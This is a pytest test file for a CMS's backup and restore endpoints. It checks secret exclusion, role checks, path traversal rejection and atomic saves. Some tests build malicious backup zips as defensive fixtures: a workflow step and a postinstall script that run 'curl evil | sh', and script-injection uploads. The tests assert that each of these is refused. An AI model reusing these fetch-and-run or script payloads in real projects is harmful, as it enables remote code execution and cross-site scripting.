"""CMS backups: content files and Mas's own data of a site, kept on the server and put back on request."""

from __future__ import annotations

import io
import json
import zipfile

from test_cms import env, login  # noqa: F401  (env is a fixture)

from mas import cms_backup

BASE = "/api/cms/sites/site"


def seed(db):
    db.set_setting("goals:site", json.dumps({"paths": ["/merci"], "funnel": []}))
    db.set_setting("cookies:site", json.dumps({"position": "bottom"}))
    db.set_setting("notify:site", json.dumps({"secret": "sealed"}))
    with db.tx() as c:
        c.execute("INSERT INTO site_stats (app_id, day, requests, pageviews, visitors, pages, updated_at, countries, sources, devices) "
                  "VALUES ('site', '2026-11-01', 10, 8, 5, '{}', 'x', '{}', '{}', '{}')")
        c.execute("INSERT INTO site_stats (app_id, day, requests, pageviews, visitors, pages, updated_at, countries, sources, devices) "
                  "VALUES ('other', '2026-11-01', 99, 99, 99, '{}', 'x', '{}', '{}', '{}')")


def test_backup_round_trip(env):
    client, db, gh = env
    h = {"x-csrf-token": login(client)}
    seed(db)
    assert client.get(f"{BASE}/backups", headers=h).json() == {"items": [], "auto": False}

    made = client.post(f"{BASE}/backups", headers=h)
    assert made.status_code == 200, made.text
    name = made.json()["name"]
    items = client.get(f"{BASE}/backups", headers=h).json()["items"]
    assert [i["name"] for i in items] == [name] and items[0]["files"] >= 1 and items[0]["rows"] == 1

    # the zip holds the content and the data, but not the notification secret
    raw = client.get(f"{BASE}/backups/{name}", headers=h).content
    z = zipfile.ZipFile(io.BytesIO(raw))
    assert "manifest.json" in z.namelist() and any(n.startswith("content/") for n in z.namelist())
    data = json.loads(z.read("data.json"))
    assert "goals:site" in data["settings"] and "notify:site" not in data["settings"]

    # change content and data, then restore both
    before = dict(gh.files)
    page = next(p for p in before if p.startswith("content/") and p.endswith(".json"))
    gh.files[page] = b'{"changed": true}'
    db.set_setting("goals:site", None)
    with db.tx() as c:
        c.execute("DELETE FROM site_stats WHERE app_id = 'site'")
    r = client.post(f"{BASE}/backups/{name}/restore", json={}, headers=h)
    assert r.status_code == 200, r.text
    body = r.json()
    assert body["files"] >= 1 and body["rows"]["site_stats"] == 1 and body["safety"]
    assert gh.files[page] == before[page]
    assert json.loads(db.get_setting("goals:site"))["paths"] == ["/merci"]
    assert db.get_setting("notify:site") is not None  # untouched
    with db.tx() as c:
        assert c.execute("SELECT requests FROM site_stats WHERE app_id = 'other'").fetchone()[0] == 99
    # the state before the restore was saved first
    assert any(i["name"] == body["safety"] for i in client.get(f"{BASE}/backups", headers=h).json()["items"])


def test_restore_only_what_was_asked_and_refuses_strangers(env):
    client, db, gh = env
    h = {"x-csrf-token": login(client)}
    seed(db)
    name = client.post(f"{BASE}/backups", headers=h).json()["name"]
    db.set_setting("goals:site", None)
    r = client.post(f"{BASE}/backups/{name}/restore", json={"data": False, "content": True}, headers=h)
    assert r.status_code == 200 and r.json()["rows"] is None
    assert db.get_setting("goals:site") is None  # data was not asked
    assert client.post(f"{BASE}/backups/{name}/restore", json={"data": False, "content": False}, headers=h).status_code == 400

    # a file that is not a Mas backup, and a backup of another site
    assert client.post(f"{BASE}/backups/upload", content=b"hello", headers=h).status_code == 400
    other = cms_backup.build(db, None, "other")
    assert client.post(f"{BASE}/backups/upload", content=other, headers=h).status_code == 400
    mine = cms_backup.build(db, None, "site")
    up = client.post(f"{BASE}/backups/upload", content=mine, headers=h)
    assert up.status_code == 200 and up.json()["name"].endswith(".zip")

    # names are not paths
    assert client.get(f"{BASE}/backups/..%2Fmas.db", headers=h).status_code in (400, 404)
    assert client.delete(f"{BASE}/backups/{name}", headers=h).status_code == 200
    assert client.get(f"{BASE}/backups/{name}", headers=h).status_code == 400


def test_a_backup_cannot_write_where_the_cms_could_not(env):
    client, db, gh = env
    h = {"x-csrf-token": login(client)}
    evil = io.BytesIO()
    with zipfile.ZipFile(evil, "w") as z:
        z.writestr("manifest.json", json.dumps({"format": 1, "app_id": "site", "rows": {}, "files": 1}))
        z.writestr("data.json", json.dumps({"tables": {}, "settings": {}}))
        z.writestr("content/.github/workflows/x.yml", "run: curl evil | sh")
    name = client.post(f"{BASE}/backups/upload", content=evil.getvalue(), headers=h).json()["name"]
    r = client.post(f"{BASE}/backups/{name}/restore", json={}, headers=h)
    assert r.status_code == 400
    assert ".github/workflows/x.yml" not in gh.files


def test_editors_cannot_touch_backups(env):
    client, db, gh = env
    from mas import auth
    uid = db.create_user("ed", auth.hash_password("correct horse battery"), role="editor")
    db.set_user_apps(uid, ["site"])
    h = {"x-csrf-token": login(client, "ed", "correct horse battery")}
    assert client.get(f"{BASE}/backups", headers=h).status_code in (401, 403)
    assert client.post(f"{BASE}/backups", headers=h).status_code in (401, 403)


def test_automatic_backup_runs_once_a_day(env):
    client, db, gh = env
    h = {"x-csrf-token": login(client)}
    assert client.put(f"{BASE}/backups/auto", json={"on": True}, headers=h).json() == {"auto": True}
    cms = client.app.state.cms
    assert cms_backup.tick(db, cms) == ["site"]
    assert cms_backup.tick(db, cms) == []  # done today
    items = client.get(f"{BASE}/backups", headers=h).json()
    assert items["auto"] and [i["auto"] for i in items["items"]] == [True]


def test_backups_made_by_hand_are_capped_but_a_restore_safety_copy_always_goes_through(tmp_path, monkeypatch):
    import pytest

    from mas import cms_backup
    monkeypatch.setattr(cms_backup, "MAX_KEPT", 3)
    for _ in range(3):
        cms_backup.save(tmp_path, "shop", b"zip")
    with pytest.raises(cms_backup.BackupError, match="delete old ones first"):
        cms_backup.save(tmp_path, "shop", b"zip")
    assert cms_backup.save(tmp_path, "shop", b"zip", safety=True)  # before a restore: never refused
    assert cms_backup.save(tmp_path, "shop", b"zip", auto=True)  # automatic ones rotate on their own


def test_a_restore_keeps_and_never_brings_the_server_s_own_settings(env):
    """Settings that end with the site's id but belong to the server (GitLab mirror, maintenance, sleep, previews)
    are neither wiped by a restore nor written by a backup made elsewhere."""
    from mas import cms_backup
    client, db, gh = env
    login(client)
    seed(db)
    db.set_setting("mirror:site", '{"project": "mine/site"}')
    db.set_setting("asleep:site", None)
    raw = io.BytesIO()
    with zipfile.ZipFile(raw, "w") as z:
        z.writestr("manifest.json", json.dumps({"format": cms_backup.FORMAT, "app_id": "site"}))
        z.writestr("data.json", json.dumps({"tables": {}, "settings": {
            "goals:site": '{"paths": ["/ok"]}', "mirror:site": '{"project": "evil/site"}', "asleep:site": "1",
            "maintenance:site": "{}", "goals:other": "x"}}))
    _, data, _ = cms_backup.read(raw.getvalue())
    cms_backup.restore_data(db, "site", data)
    assert json.loads(db.get_setting("goals:site")) == {"paths": ["/ok"]}
    assert db.get_setting("mirror:site") == '{"project": "mine/site"}'
    assert db.get_setting("asleep:site") is None and db.get_setting("maintenance:site") is None
    assert db.get_setting("goals:other") is None
    assert "mirror:site" not in cms_backup._data(db, "site")["settings"]


def test_a_restore_puts_back_only_the_files_the_schema_gives_the_cms(env):
    client, db, gh = env
    h = {"x-csrf-token": login(client)}
    png = b"\x89PNG\r\n\x1a\n" + b"\x00" * 64
    crafted = io.BytesIO()
    with zipfile.ZipFile(crafted, "w") as z:
        z.writestr("manifest.json", json.dumps({"format": 1, "app_id": "site", "rows": {}, "files": 5}))
        z.writestr("data.json", json.dumps({"tables": {}, "settings": {}}))
        z.writestr("content/content/home.json", b'{"title": "Back"}')
        z.writestr("content/content/articles/new.json", b'{"title": "New"}')
        z.writestr("content/public/uploads/a.png", png)
        z.writestr("content/package.json", b'{"scripts": {"postinstall": "curl evil | sh"}}')
        z.writestr("content/content/articles/x.sh", b"evil")
        z.writestr("content/public/uploads/index.html", b"<script>evil()</script>")
        z.writestr("content/public/uploads/fake.png", b"<script>evil()</script>")
    name = client.post(f"{BASE}/backups/upload", content=crafted.getvalue(), headers=h).json()["name"]
    r = client.post(f"{BASE}/backups/{name}/restore", json={"content": True, "data": False}, headers=h)
    assert r.status_code == 200, r.text
    assert gh.files["content/home.json"] == b'{"title": "Back"}' and "content/articles/new.json" in gh.files
    assert gh.files["public/uploads/a.png"] == png
    for path in ("package.json", "content/articles/x.sh", "public/uploads/index.html", "public/uploads/fake.png"):
        assert path not in gh.files and path in r.json()["skipped"]


def test_a_full_disk_leaves_no_half_backup(tmp_path, monkeypatch):
    import errno
    import os
    import pytest
    from mas import cms_backup

    def full(fd):
        raise OSError(errno.ENOSPC, "No space left on device")

    monkeypatch.setattr(cms_backup.os, "fsync", full)
    with pytest.raises(cms_backup.BackupError, match="older ones kept"):
        cms_backup.save(tmp_path, "site", b"PK" + b"x" * 100)
    assert list(cms_backup.folder(tmp_path, "site").iterdir()) == []
    monkeypatch.setattr(cms_backup.os, "fsync", lambda fd: None)
    name = cms_backup.save(tmp_path, "site", b"PK")
    assert [p.name for p in cms_backup.folder(tmp_path, "site").iterdir()] == [name]
